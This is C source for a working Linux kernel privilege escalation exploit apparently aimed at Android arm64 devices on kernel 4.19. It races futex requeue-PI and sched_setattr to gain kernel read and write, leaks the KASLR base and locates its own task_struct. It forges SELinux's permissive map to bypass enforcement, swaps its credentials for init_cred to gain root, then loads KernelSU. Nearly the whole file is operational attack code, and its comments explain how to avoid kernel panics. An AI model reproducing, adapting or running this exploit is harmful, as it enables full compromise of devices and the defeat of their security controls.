#include "common.h"

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int main_route_delay_usec;
uint64_t kaslr_base;
uint64_t kaslr_slide;

#define DIRECT_WRITE_ATTEMPTS 3
int direct_attempt_seq = 1;
int direct_tail_marker_wanted;
int direct_tail_marker_pid;
int direct_slot_limit = 6;
static int direct_root_reached;

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);

  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0) {
    pr_error("waiter lock chain errno=%d\n", errno);
  }

  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) {
    usleep(1000);
  }

  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;

  atomic_store(&waiter_waiting, 1);
  futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);

  do_pselect_fake_lock_route();
  atomic_store(&route_done, 1);

  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) {
    usleep(1000);
  }
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();

  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) {
    pr_error("owner lock target errno=%d\n", errno);
  }

  while (!atomic_load(&waiter_ready)) {
    usleep(1000);
  }

  atomic_store(&owner_started, 1);
  futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  atomic_store(&owner_chain_done, 1);

  for (;;) {
    sleep(1);
  }
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pin_to_core(CONSUMER_CORE);

  int seen = 0;

  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      __asm__ volatile("yield" ::: "memory");
      continue;
    }

    seen = seq;
    int tid = atomic_load(&waiter_tid);
    if (!wait_thread_sendmsg_blocked(tid, 2000)) {
      pr_warning("consumer waiter tid=%d not blocked in sendmsg seq=%d\n", tid, seq);
      atomic_store(&punch_consume_go, 0);
      atomic_store(&route_done, 1);
      continue;
    }
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      if (atomic_load(&punch_consume_stop) ||
          atomic_load(&punch_consume_go) != seq) {
        continue;
      }
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) {
        usleep((useconds_t)delay_usec);
      }
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) {
          break;
        }
        atomic_fetch_add(&consumer_calls, 1);
        errno = 0;
        long sched_ret = sched_setattr_tid(tid, PSELECT_CONSUMER_NICE);
        int sched_errno = errno;
        if (sched_ret == 0) {
          atomic_fetch_add(&consumer_success, 1);
        } else {
          pr_info("consumer sched_setattr seq=%d ret=%ld errno=%d tid=%d "
                  "fake_lock=%016zx fake_w0=%016zx\n",
                  seq, sched_ret, sched_errno, tid, fake_lock, fake_w0);
        }
        atomic_store(&route_done, 1);
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }

  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0;
  f_pi_target = 0;
  f_pi_chain = 0;
  atomic_store(&waiter_ready, 0);
  atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0);
  atomic_store(&owner_chain_done, 0);
  atomic_store(&route_done, 0);
  atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0);
  atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0);
  atomic_store(&consumer_success, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
}

void run_main_route_threads(void) {
  reset_main_route_state();

  pthread_t waiter;
  pthread_t owner;
  pthread_t consumer;
  SYSCHK(pthread_create(&waiter, NULL, waiter_thread, NULL));
  SYSCHK(pthread_create(&owner, NULL, owner_thread, NULL));
  SYSCHK(pthread_create(&consumer, NULL, consumer_thread, NULL));

  while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started)) {
    usleep(1000);
  }

  usleep(100000);
  errno = 0;
  futex_op(&f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);

  while (!atomic_load(&route_done)) {
    usleep(10000);
  }
}

static int direct_read_boot_id_raw(unsigned char raw[16]) {
  char text[64];
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    pr_warning("direct boot_id open failed errno=%d\n", errno);
    return 0;
  }

  ssize_t n = read(fd, text, sizeof(text) - 1);
  int saved_errno = errno;
  close(fd);
  if (n <= 0) {
    pr_warning("direct boot_id read failed ret=%zd errno=%d\n",
               n, saved_errno);
    return 0;
  }
  text[n] = 0;

  int high = -1;
  int out = 0;
  for (ssize_t i = 0; i < n && out < 16; i++) {
    int value = hex_value(text[i]);
    if (value < 0) {
      continue;
    }
    if (high < 0) {
      high = value;
    } else {
      raw[out++] = (unsigned char)((high << 4) | value);
      high = -1;
    }
  }
  if (out != 16) {
    pr_warning("direct boot_id parse failed bytes=%d ret=%zd\n", out, n);
    return 0;
  }
  return 1;
}

enum direct_r64_result {
  DIRECT_R64_FATAL = -1,
  DIRECT_R64_RETRY = 0,
  DIRECT_R64_OK = 1,
};

static int direct_pin_verify_cpu(
    const char *phase, const char *name, int attempt, int idx, int *cpu_out) {
  pin_to_core((size_t)direct_root_cpu);
  errno = 0;
  int cpu = sched_getcpu();
  int saved_errno = errno;
  if (cpu_out) {
    *cpu_out = cpu;
  }
  if (cpu != direct_root_cpu) {
    pr_error("direct-r64-fatal name=%s phase=%s attempt=%d idx=%d "
             "reason=cpu-mismatch expected_cpu=%u observed_cpu=%d errno=%d "
             "pid=%d tid=%ld\n",
             name, phase, attempt, idx, direct_root_cpu, cpu, saved_errno,
             getpid(), syscall(SYS_gettid));
    return 0;
  }
  return 1;
}

static int direct_read_shape0_exact64_once(
    uintptr_t q, uint64_t *value, const char *name,
    int attempt, int *write_idx) {
  /* boot_id ctl_table .data pointer slot: writing q here makes proc_do_uuid
   * read the 16 bytes at q (proc_do_uuid: uuid = table->data). */
  const uintptr_t b = canon_addr(RANDOM_TABLE_BOOTID_DATA_FIELD_IMAGE);

  /*
   * Q1 是 KASLR 后的 image/data 地址，Q2 才是 direct-map 地址；因此这里
   * 只要求 Q 为内核指针，具体地址域由两个调用者分别收紧。
   */
  if (!value || !write_idx || !is_kernel_ptr(b) || !is_kernel_ptr(q) ||
      (b & 3) != 0 || (q & 7) != 0 || q > UINTPTR_MAX - 16) {
  /* note: sysctl_bootid (b) is only 4-aligned on this kernel (0x...45d4);
   * arm64 permits the 8-byte store / rb_node field access at 4-mod-8. */
    pr_error("direct-r64-fatal name=%s phase=precheck attempt=%d "
             "reason=bad-address B=%016zx Q=%016zx Q8=%016zx Q16=%016zx\n",
             name, attempt, b, q, q + 8, q + 16);
    return DIRECT_R64_FATAL;
  }

  int idx = (*write_idx)++;
  if (idx >= direct_slot_limit) {
    pr_error("direct-r64-fatal name=%s phase=slot-limit idx=%d limit=%d\n",
             name, idx, direct_slot_limit);
    return DIRECT_R64_FATAL;
  }
  int cpu_before = -1;
  int cpu_after_trigger = -1;
  int cpu_after_read = -1;
  if (!direct_pin_verify_cpu(
          "before-shape0", name, attempt, idx, &cpu_before)) {
    return DIRECT_R64_FATAL;
  }

  pr_success("direct-r64-plan name=%s attempt=%d/%d idx=%d shape=0 "
             "cpu=%d pid=%d tid=%ld B=%016zx Q=%016zx Q8=%016zx Q16=%016zx\n",
             name, attempt, DIRECT_WRITE_ATTEMPTS, idx, cpu_before,
             getpid(), syscall(SYS_gettid), b, q, q + 8, q + 16);

  if (!direct_pselect_write_once(b, q, 0, idx)) {
    pr_warning("direct-r64-retry name=%s attempt=%d idx=%d "
               "reason=primitive-miss B=%016zx Q=%016zx\n",
               name, attempt, idx, b, q);
    return DIRECT_R64_RETRY;
  }

  /* 子进程退出后，父线程必须先回到 CPU7，才能读取 CPU7 的 __entry_task。 */
  if (!direct_pin_verify_cpu(
          "after-shape0", name, attempt, idx, &cpu_after_trigger)) {
    return DIRECT_R64_FATAL;
  }

  /* For the init_task.tasks.prev read: fork a marker child right here (after
   * the write child exited, before boot_id is read) so the tail observed by
   * the read is our own leader child -- a tiny window with no fork in it. */
  if (direct_tail_marker_wanted) {
    pid_t mk = fork();
    if (mk == 0) {
      for (;;) {
        pause();
      }
    }
    if (mk < 0) {
      pr_error("direct tail marker fork failed errno=%d\n", errno);
      direct_tail_marker_wanted = 0;
      return DIRECT_R64_FATAL;
    }
    direct_tail_marker_pid = mk;
    direct_tail_marker_wanted = 0;
    pr_success("direct tail marker pid=%d\n", (int)mk);
  }

  unsigned char raw[16] = {0};
  if (!direct_read_boot_id_raw(raw)) {
    pr_error("direct-r64-fatal name=%s phase=proc-read attempt=%d idx=%d "
             "reason=read-or-parse-failed triggered=1 B=%016zx Q=%016zx\n",
             name, attempt, idx, b, q);
    return DIRECT_R64_FATAL;
  }

  if (!direct_pin_verify_cpu(
          "after-proc-read", name, attempt, idx, &cpu_after_read)) {
    return DIRECT_R64_FATAL;
  }

  uint64_t got = 0;
  uint64_t sidecar = 0;
  memcpy(&got, raw, sizeof(got));
  memcpy(&sidecar, raw + 8, sizeof(sidecar));
  unsigned int expected_raw8 = (unsigned int)(b & 0xff);
  int oracle_ok = sidecar == (uint64_t)b && raw[8] == expected_raw8;

  pr_success("direct-r64-oracle name=%s attempt=%d idx=%d shape=0 "
             "cpu_before=%d cpu_after_trigger=%d cpu_after_read=%d "
             "value=%016llx sidecar=%016llx expected_sidecar=%016zx "
             "raw8=%02x expected_raw8=%02x ok=%d\n",
             name, attempt, idx, cpu_before, cpu_after_trigger, cpu_after_read,
             (unsigned long long)got, (unsigned long long)sidecar, b,
             (unsigned int)raw[8], expected_raw8, oracle_ok);
  if (!oracle_ok) {
    pr_error("direct-r64-fatal name=%s phase=oracle attempt=%d idx=%d "
             "reason=shape0-poststate-mismatch triggered=1\n",
             name, attempt, idx);
    return DIRECT_R64_FATAL;
  }

  *value = got;
  return DIRECT_R64_OK;
}

static int direct_trigger_write64(
    const char *name, uintptr_t target, uintptr_t value,
    int shape, int *write_idx) {
  for (int attempt = 1; attempt <= DIRECT_WRITE_ATTEMPTS; attempt++) {
    int idx = (*write_idx)++;
    if (idx >= direct_slot_limit) {
      pr_error("direct-step %s slot-limit idx=%d limit=%d\n", name, idx,
               direct_slot_limit);
      return 0;
    }
    pr_success("direct-step %s attempt=%d/%d target=%016zx value=%016zx\n",
               name, attempt, DIRECT_WRITE_ATTEMPTS, target, value);
    if (direct_pselect_write_once(target, value, shape, idx)) {
      return 1;
    }
  }
  return 0;
}

static int direct_trigger_write64_followup(
    const char *name, uintptr_t target, uintptr_t value, int shape,
    uintptr_t followup_target, int *write_idx) {
  int idx = (*write_idx)++;
  if (idx + DIRECT_WRITE_ATTEMPTS >= direct_slot_limit) {
    pr_error("direct-step %s slot-limit idx=%d limit=%d\n", name, idx,
             direct_slot_limit);
    return 0;
  }
  int followup_idx = *write_idx;
  *write_idx += DIRECT_WRITE_ATTEMPTS;
  pr_success("direct-step %s target=%016zx value=%016zx "
             "followup=%016zx\n",
             name, target, value, followup_target);
  return direct_pselect_write_followup_once(
      target, value, shape, idx, followup_target, followup_idx);
}

static int direct_read_enforcing(void) {
  char value[16];
  read_first_line("/sys/fs/selinux/enforce", value, sizeof(value));
  if (value[0] == '0' && value[1] == 0) {
    return 0;
  }
  if (value[0] == '1' && value[1] == 0) {
    return 1;
  }
  return -1;
}

static int direct_reload_selinux_policy(size_t *policy_size) {
  int policy_fd = open("/sys/fs/selinux/policy", O_RDONLY | O_CLOEXEC);
  if (policy_fd < 0) {
    return 0;
  }
  struct stat st;
  if (fstat(policy_fd, &st) != 0 || st.st_size <= 0 ||
      st.st_size > 32 * 1024 * 1024) {
    close(policy_fd);
    return 0;
  }
  size_t len = (size_t)st.st_size;
  unsigned char *policy = malloc(len);
  if (!policy) {
    close(policy_fd);
    return 0;
  }
  size_t done = 0;
  while (done < len) {
    ssize_t got = read(policy_fd, policy + done, len - done);
    if (got < 0 && errno == EINTR) {
      continue;
    }
    if (got <= 0) {
      free(policy);
      close(policy_fd);
      return 0;
    }
    done += (size_t)got;
  }
  close(policy_fd);

  int load_fd = open("/sys/fs/selinux/load", O_WRONLY | O_CLOEXEC);
  if (load_fd < 0) {
    free(policy);
    return 0;
  }
  ssize_t wrote;
  do {
    wrote = write(load_fd, policy, len);
  } while (wrote < 0 && errno == EINTR);
  int saved_errno = errno;
  close(load_fd);
  free(policy);
  errno = saved_errno;
  if (wrote != (ssize_t)len) {
    return 0;
  }
  if (policy_size) {
    *policy_size = len;
  }
  return 1;
}

static int direct_run_id(void) {
  pid_t child = fork();
  if (child < 0) {
    return 0;
  }
  if (child == 0) {
    execl("/system/bin/id", "id", (char *)NULL);
    _exit(127);
  }

  int status = 0;
  for (;;) {
    pid_t got = waitpid(child, &status, 0);
    if (got == child) {
      break;
    }
    if (got < 0 && errno == EINTR) {
      continue;
    }
    return 0;
  }
  return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}


/* ---- 4.19 port additions ---- */
static int direct_read64(uintptr_t q, uint64_t *value, const char *name,
                         int *write_idx) {
  for (int attempt = 1; attempt <= DIRECT_WRITE_ATTEMPTS; attempt++) {
    int rr = direct_read_shape0_exact64_once(q, value, name, attempt,
                                             write_idx);
    if (rr == DIRECT_R64_OK) {
      return 1;
    }
    if (rr == DIRECT_R64_FATAL) {
      return 0;
    }
  }
  return 0;
}

/* 4.19 own-task lookup.
 * Only thread-group leaders are linked into init_task.tasks (kernel/fork.c
 * copy_process: list_add_tail_rcu(&p->tasks, &init_task.tasks) is inside
 * `if (thread_group_leader(p))`; pthread threads only go to thread_group /
 * thread_node).  The pool of leaders is mostly created by the rest of the
 * system, and our transient fork children vanish again, so the list tail is
 * NOT our task.
 *
 * run_exploit() therefore runs the whole direct stage inside a freshly
 * forked child D (a leader).  D is appended to init_task.tasks when forked;
 * every direct read forks a transient grandchild X, X exits and is removed,
 * which returns the tail to D.  Reading init_task.tasks.prev then yields D's
 * own task_struct (pid == tgid == getpid()).
 *
 * Read side effects: init_task+0x4b8 read writes B to init_task+0x4c0
 * (pushable_tasks.prio; unused for the idle task); task+0x5b0 read writes B
 * to task+0x5b8 (stack_canary; arm64 uses the global __stack_chk_guard). */
static int direct_find_own_task(uint64_t *out, int *write_idx) {
  uintptr_t init_tasks = canon_addr(INIT_TASK) + TASK_TASKS_OFF;
  pid_t want = getpid();

  /* Read init_task.tasks.prev after the write child exited; a marker child
   * is forked inside direct_read_shape0_exact64_once just before boot_id is
   * read, so the tail (tasks.prev) is that marker (a thread-group leader,
   * the only kind linked into init_task.tasks). */
  direct_tail_marker_wanted = 1;
  direct_tail_marker_pid = 0;
  uint64_t tail_node = 0;
  if (!direct_read64(init_tasks + 8, &tail_node, "init_tasks_prev",
                     write_idx)) {
    direct_tail_marker_wanted = 0;
    return 0;
  }
  pid_t marker = (pid_t)direct_tail_marker_pid;
  if (marker <= 0) {
    pr_error("direct tail marker missing\n");
    return 0;
  }
  if (!is_direct_ptr((uintptr_t)(tail_node - TASK_TASKS_OFF))) {
    pr_error("direct tail bad node=%016llx\n", (unsigned long long)tail_node);
    return 0;
  }
  uint64_t mtask = tail_node - TASK_TASKS_OFF;
  uint64_t pidtgid = 0;
  if (!direct_read64(mtask + TASK_PID_OFF, &pidtgid, "tail_pidtgid",
                     write_idx)) {
    return 0;
  }
  int tgid = (int)(uint32_t)(pidtgid >> 32);
  int pid = (int)(uint32_t)pidtgid;
  pr_success("direct tail marker=%d task=%016llx tgid=%d pid=%d\n",
             (int)marker, (unsigned long long)mtask, tgid, pid);
  if (pid != (int)marker || tgid != (int)marker) {
    pr_warning("direct tail is not the marker; retry with a fresh worker\n");
    return 0;
  }
  /* Do NOT read marker->real_parent (0x5c0): the read gadget's rb side
   * write lands at q+8 = marker->parent (0x5c8) and forget_original_parent()
   * of this worker would then hit
   *   BUG_ON((!t->ptrace) != (t->parent == father))
   * (exit.c:687) -> kernel panic.  Instead read marker->sibling.next
   * (0x5e0): the marker is the worker's only child, so sibling.next ==
   * &worker->children == worker_task + TASK_CHILDREN_OFF (0x5d0).  The
   * side write lands on marker->sibling.prev (0x5e8), and
   * list_splice_tail_init() in forget_original_parent()
   * re-assigns first->prev, healing it. */
  uint64_t sibling_next = 0;
  if (!direct_read64(mtask + TASK_SIBLING_OFF, &sibling_next,
                     "marker_sibling_next", write_idx)) {
    return 0;
  }
  if (!is_direct_ptr((uintptr_t)(sibling_next - TASK_CHILDREN_OFF))) {
    pr_error("direct marker sibling bad=%016llx\n",
             (unsigned long long)sibling_next);
    return 0;
  }
  uint64_t parent = sibling_next - TASK_CHILDREN_OFF;
  uint64_t ppidtgid = 0;
  if (!direct_read64(parent + TASK_PID_OFF, &ppidtgid, "parent_pidtgid",
                     write_idx)) {
    return 0;
  }
  int ptgid = (int)(uint32_t)(ppidtgid >> 32);
  int ppid = (int)(uint32_t)ppidtgid;
  if (ptgid != want || ppid != want) {
    pr_error("direct parent mismatch task=%016llx tgid=%d pid=%d want=%d\n",
             (unsigned long long)parent, ptgid, ppid, (int)want);
    return 0;
  }
  pr_success("direct found own task=%016llx tgid=%d pid=%d\n",
             (unsigned long long)parent, ptgid, ppid);
  *out = parent;
  return 1;
}

static int run_direct_root_stage(void) {
  /* Each direct worker forks with attempt number direct_attempt_seq and
   * uses its own disjoint slot window [base, base+6) of the payload page
   * (the slots are never reused: a successful chain walk leaves a pointer
   * to the waiter thread's kernel stack inside the lock's waiter tree, and
   * that stack dies when the worker exits). */
  direct_slot_limit = direct_attempt_seq * 9;
  int write_idx = (direct_attempt_seq - 1) * 9;

  /* The single payload page for the direct stage was prepared by the parent
   * before fork (see run_exploit) so that this process stays the newest
   * thread-group leader (init_task.tasks tail) and can find itself. */
  if (!page_base || !fake_lock || !fake_task) {
    pr_error("direct payload page missing page=%016zx lock=%016zx task=%016zx\n",
             page_base, fake_lock, fake_task);
    return 0;
  }

  pr_success("direct mode=init_cred runtime_cpu=%d\n", direct_root_cpu);
  pr_success("direct-step direct_root_enter uid=%u pid=%d\n",
             getuid(), getpid());

  int entry_cpu = -1;
  if (!direct_pin_verify_cpu(
          "root-enter", "root-stage", 0, write_idx, &entry_cpu)) {
    return 0;
  }
  pr_success("direct-root-parent cpu=%d pid=%d tid=%ld\n",
             entry_cpu, getpid(), syscall(SYS_gettid));

  /* 4.19 port: locate own task_struct via init_task.tasks.prev (tail).
   * This direct stage runs in a freshly forked leader process, so the tail
   * is our own task. */
  uint64_t task = 0;
  if (!direct_find_own_task(&task, &write_idx)) {
    pr_error("direct own-task lookup failed cpu=%d\n", direct_root_cpu);
    return 0;
  }
  pr_success("direct entry sample task=%016llx pid=%d cpu=%d\n",
             (unsigned long long)task, getpid(), direct_root_cpu);

  int enforcing = direct_read_enforcing();
  if (enforcing < 0) {
    pr_error("direct cannot read selinux enforcing state\n");
    return 0;
  }
  pr_success("direct pre-cred selinux preserved enforcing=%d\n", enforcing);

  /* SELinux bypass on this kernel: CONFIG_SECURITY_SELINUX_DEVELOP is not
   * set, so selinux_state has no `enforcing` field and enforcing_enabled()
   * is compiled to constant true (no setenforce).  Clearing initialized is
   * NOT usable: selinux_inode_init_security() then returns -EOPNOTSUPP and
   * ext4/f2fs abort inode creation (ext4 xattr_security/ialloc, f2fs dir.c).
   * Instead make SELinux domains permissive via the policy permissive_map:
   * security_compute_av() checks
   *   ebitmap_get_bit(&policydb.permissive_map, scontext->type)
   * and sets AVD_FLAGS_PERMISSIVE, and avc_denied() then returns 0 (allow).
   * Plant a fake ebitmap_node chain (covers type values 0..6143, all bits
   * set) in the payload page (written by prepare_skb_payload) and point
   * permissive_map at it: node ptr @selinux_ss+0x1d0, highbit @+0x1d8.
   * Both writes use the payload node address as `value`, so the rb
   * side-write overwrites head->maps[0] (node+8) only; maps[1..] stay.
   * Do this before the credential switch (worker still under shell SID). */
  uintptr_t selinux_ss = canon_addr(SELINUX_SS_IMAGE);
  uintptr_t eb_node = (uintptr_t)(page_base + SKB_DATA_DELTA +
                                  SELINUX_EBITMAP_NODE_OFF);
  if (!direct_trigger_write64("selinux_permissive_node",
                              selinux_ss + SELINUX_SS_PERMISSIVE_MAP_OFF,
                              eb_node, 0, &write_idx)) {
    pr_error("direct selinux permissive node write failed\n");
    return 0;
  }
  if (!direct_trigger_write64(
          "selinux_permissive_highbit",
          selinux_ss + SELINUX_SS_PERMISSIVE_MAP_OFF + 8,
          eb_node, 0, &write_idx)) {
    pr_error("direct selinux permissive highbit write failed\n");
    return 0;
  }

  uintptr_t init_cred = canon_addr(INIT_CRED);
  uintptr_t real_cred_slot = (uintptr_t)task + TASK_REAL_CRED_OFF;
  uintptr_t cred_slot = (uintptr_t)task + TASK_CRED_OFF;
  pr_success("direct-step before_init_cred uid=%u pid=%d task=%016llx\n",
             getuid(), getpid(), (unsigned long long)task);

  /* 4.19 cred layout: usage@0 (4B), uid@4, gid@8, suid@0xc ...
   * shape 1 (tree_pc=target-8, tree_right=value) writes target-8 into
   * *(value) -> clobbers usage+uid of init_cred (uid becomes 0xffffff..).
   * shape 0 (tree_pc=value, tree_left=target) writes value into *(target)
   * and writes target into *(value+8) -> clobbers only gid+suid, uid/euid
   * stay 0. */
  if (!direct_trigger_write64(
          "install_real_cred", real_cred_slot, init_cred, 0, &write_idx)) {
    pr_error("direct real_cred install failed\n");
    return 0;
  }
#if SELINUX_ENFORCING
  uintptr_t selinux_target = canon_addr(SELINUX_ENFORCING);
  if (!direct_trigger_write64_followup(
          "install_cred_then_selinux_zero", cred_slot, init_cred, 0,
          selinux_target, &write_idx)) {
    pr_error("direct cred install failed\n");
    return 0;
  }
#else
  /* 4.19: selinux_enforcing not located; kernel cred from init_cred keeps
   * u:r:kernel:s0 which passes enforcing mode. */
  if (!direct_trigger_write64(
          "install_cred_419", cred_slot, init_cred, 0, &write_idx)) {
    pr_error("direct cred install failed\n");
    return 0;
  }
#endif
  direct_root_reached = 1;

  /* Refcount compensation: our two shape-0 writes set task->real_cred and
   * task->cred to init_cred without get_cred().  The setresgid/setresuid
   * below call commit_creds(), which does put_cred(old=init_cred) twice;
   * init_cred.usage starts at 4, so without compensation each attempt
   * drops it by 2 and the second attempt freed the static init_cred via
   * RCU (put_cred_rcu -> kmem_cache_free on non-slab memory -> panic seen
   * in pid 32419 "Jit thread pool").  Pin two extra references: every
   * open() stores file->f_cred = get_cred(current_cred), so opening two
   * files adds +2; keep them alive in a pause() child that outlives the
   * worker so exit_files() of the worker only drops fd refs, not f_cred. */
  int pin_fd1 = open("/dev/null", O_RDONLY | O_CLOEXEC);
  int pin_fd2 = open("/dev/null", O_RDONLY | O_CLOEXEC);
  (void)pin_fd1;
  (void)pin_fd2;
  pid_t pin_child = fork();
  if (pin_child == 0) {
    for (;;) {
      pause();
    }
  }

  /* shape 0 leaves *(init_cred+8) = cred slot address (gid/suid clobbered).
   * Commit fresh creds so all id fields are 0 again (caps/user_ns/security
   * are inherited from the current cred). */
  (void)syscall(SYS_setresgid, 0, 0, 0);
  (void)syscall(SYS_setresuid, 0, 0, 0);
  pr_success("direct id-normalise uid=%u euid=%u gid=%u egid=%u\n",
             getuid(), geteuid(), getgid(), getegid());

  if (!restore_initial_affinity()) {
    pr_error("restore initial CPU affinity failed errno=%d\n", errno);
    return 0;
  }

  /* Do not reload the SELinux policy here (nor the original popsicle step
   * selinux_enforcing=0): this kernel has no enforcing variable, and a
   * policy reload re-reads the binary policy, which would wipe the
   * permissive_map ebitmap node we planted. */
  size_t policy_size = 0;
  int enforcing_after = direct_read_enforcing();
  pr_success("direct credential result uid=%u euid=%u gid=%u egid=%u "
             "task=%016llx init_cred=%016zx selinux=%d->%d "
             "policy_reload=%zu\n",
             getuid(), geteuid(), getgid(), getegid(),
             (unsigned long long)task, init_cred, enforcing, enforcing_after,
             policy_size);

  int id_ok = direct_run_id();
  errno = 0;
  int ksu_ok = ksu_late_load();
  int ksu_errno = errno;
  int root_ok = getuid() == 0 && geteuid() == 0 && id_ok && ksu_ok;
  pr_success("direct-root-summary root=%d id=%d ksu=%d/%d "
             "selinux=%d->%d uid=%u euid=%u gid=%u egid=%u\n",
             root_ok, id_ok, ksu_ok, ksu_errno,
             enforcing, enforcing_after,
             getuid(), geteuid(), getgid(), getegid());
  return root_ok;
}

int run_exploit(int argc, char **argv) {
  disable_rseq_for_thread();
  set_unbuffer();
  set_limit();
  (void)argc;
  (void)argv;
  if (!init_direct_root_cpu()) {
    pr_error("runtime performance CPU detection failed errno=%d\n", errno);
    return 1;
  }
  log_startup_context();

  pin_to_core(CORE);
  if (!slide_leak_kernel_base()) {
    pr_error("slide kaslr leak failed\n");
    return 1;
  }

  /*
   * slide 的 skb 已经被子进程消费，KASLR 也已读回；在父进程中释放本代
   * reclaim socket 与残留 mm pin，避免 direct worker 只关闭继承副本、
   * 而父进程仍把旧 partial slab 保活。
   */
  close_reclaim_sockets();
  cleanup_page_prepare_state();
  page_base = 0;
  fake_lock = 0;
  fake_w0 = 0;
  fake_task = 0;
  pr_info("slide generation released before direct stage\n");

  /* Prepare the single direct payload page here (not inside the direct
   * child) so that after the fork the child is the newest thread-group
   * leader in init_task.tasks and becomes the list tail. */
  page_base = prepare_good_kernel_page(PAGE_PAYLOAD_SLIDE);
  if (!page_base || !fake_lock || !fake_task) {
    pr_error("direct payload page prepare failed\n");
    return 2;
  }
  pr_success("direct payload page=%016zx lock=%016zx task=%016zx\n",
             page_base, fake_lock, fake_task);

  /* Run the direct stage in a freshly forked child (a thread-group leader,
   * the only kind linked into init_task.tasks).  If the list tail was stolen
   * by another task, retry with a new child. */
  for (int attempt = 1; attempt <= 4; attempt++) {
    direct_attempt_seq = attempt;
    pid_t d = fork();
    if (d == 0) {
      int ok = run_direct_root_stage();
      /* Exit code 2: root was reached but a later stage (KernelSU load)
       * failed.  Do not retry the exploit in the same boot -- repeated
       * exploitation on 4.19 is risky (stale pi_blocked_on / module state). */
      _exit(ok ? 0 : (direct_root_reached ? 2 : 1));
    }
    if (d < 0) {
      pr_error("direct fork failed errno=%d\n", errno);
      return 2;
    }
    int st = 0;
    for (;;) {
      pid_t got = waitpid(d, &st, 0);
      if (got == d) {
        break;
      }
      if (got < 0 && errno == EINTR) {
        continue;
      }
      st = 0;
      break;
    }
    if (WIFEXITED(st) && WEXITSTATUS(st) == 2) {
      pr_error("direct stage failed after reaching root (no retry)\n");
      return 3;
    }
    if (WIFEXITED(st) && WEXITSTATUS(st) == 0) {
      pr_success("direct stage ok attempt=%d\n", attempt);
      return 0;
    }
    pr_warning("direct stage attempt=%d failed status=0x%x\n", attempt, st);
    usleep(100000);
  }
  pr_error("direct stage failed after retries\n");
  return 2;
}
